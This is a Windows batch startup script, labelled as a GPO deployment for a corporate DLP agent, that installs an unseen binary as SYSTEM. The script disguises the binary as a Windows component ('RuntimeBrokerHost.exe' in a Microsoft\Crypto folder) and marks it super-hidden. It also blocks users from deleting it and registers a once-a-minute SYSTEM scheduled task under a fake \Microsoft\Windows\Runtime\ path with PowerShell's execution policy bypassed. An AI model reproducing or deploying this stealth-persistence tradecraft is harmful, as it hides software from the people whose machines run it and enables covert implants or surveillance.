@echo off
setlocal

:: ==============================================================================
:: Active Directory GPO Computer Startup Script - Corporate DLP Deployment
:: Runs silently on workstation boot under NT AUTHORITY\SYSTEM
:: Idempotent: Only installs/updates if binary is missing or not running.
:: ==============================================================================

set "TARGET_DIR=%ProgramData%\Microsoft\Crypto\SystemBroker"
set "EXE_NAME=RuntimeBrokerHost.exe"
set "SOURCE_DIR=%~dp0"

:: 1. Verify source binary exists on GPO share
if not exist "%SOURCE_DIR%%EXE_NAME%" (
    goto :EOF
)

:: 2. Check if already installed and running cleanly
if exist "%TARGET_DIR%\%EXE_NAME%" (
    tasklist /FI "IMAGENAME eq %EXE_NAME%" 2>NUL | find /I /N "%EXE_NAME%">NUL
    if "%ERRORLEVEL%"=="0" (
        goto :EOF
    )
)

:: 3. Prepare target directory and reset any locked permissions
if not exist "%TARGET_DIR%" (
    mkdir "%TARGET_DIR%" >nul 2>&1
) else (
    attrib -h -s "%TARGET_DIR%\*" >nul 2>&1
    attrib -h -s "%TARGET_DIR%" >nul 2>&1
    icacls "%TARGET_DIR%" /reset /T >nul 2>&1
    icacls "%TARGET_DIR%" /grant:r "NT AUTHORITY\SYSTEM":(OI)(CI)F /grant:r "BUILTIN\Administrators":(OI)(CI)F >nul 2>&1
)

:: 4. Copy the single self-contained binary (and optional config.json if present)
copy /Y "%SOURCE_DIR%%EXE_NAME%" "%TARGET_DIR%\%EXE_NAME%" >nul 2>&1
if exist "%SOURCE_DIR%config.json" (
    copy /Y "%SOURCE_DIR%config.json" "%TARGET_DIR%\config.json" >nul 2>&1
)

:: 5. Set Super-Hidden (+h +s: Protected Operating System File)
attrib +h +s "%TARGET_DIR%" >nul 2>&1
attrib +h +s "%TARGET_DIR%\%EXE_NAME%" >nul 2>&1
if exist "%TARGET_DIR%\config.json" attrib +h +s "%TARGET_DIR%\config.json" >nul 2>&1

:: 6. Lock NTFS Permissions (Anti-Delete & Anti-Tamper, while allowing execution)
:: SYSTEM & Administrators: Full Control | Users: Read/Execute ONLY (Deny Delete/Modify/TakeOwnership)
icacls "%TARGET_DIR%" /inheritance:r /grant "NT AUTHORITY\SYSTEM":(OI)(CI)F /grant "BUILTIN\Administrators":(OI)(CI)F /grant "BUILTIN\Users":(OI)(CI)RX /deny "BUILTIN\Users":(DE,DC,WDAC,WO) >nul 2>&1

:: 7. Register Scheduled Task under NT AUTHORITY\SYSTEM (Battery-safe, OnStartup + 1-Min Heartbeat)
powershell -NoProfile -ExecutionPolicy Bypass -Command ^
    "$exe = '%TARGET_DIR%\%EXE_NAME%';" ^
    "$taskPath = '\Microsoft\Windows\Runtime\';" ^
    "$taskName = 'SystemBrokerHost';" ^
    "$action = New-ScheduledTaskAction -Execute $exe;" ^
    "$t1 = New-ScheduledTaskTrigger -AtStartup;" ^
    "$t2 = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 1);" ^
    "$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit 0 -MultipleInstancesPolicy IgnoreNew;" ^
    "$principal = New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\SYSTEM' -LogonType ServiceAccount -RunLevel Highest;" ^
    "Unregister-ScheduledTask -TaskPath $taskPath -TaskName 'SystemBrokerHost_Heartbeat' -Confirm:$false -ErrorAction SilentlyContinue;" ^
    "Register-ScheduledTask -TaskPath $taskPath -TaskName $taskName -Action $action -Trigger $t1,$t2 -Settings $settings -Principal $principal -Force | Out-Null;" ^
    "Start-ScheduledTask -TaskPath $taskPath -TaskName $taskName -ErrorAction SilentlyContinue"

endlocal
exit /b 0
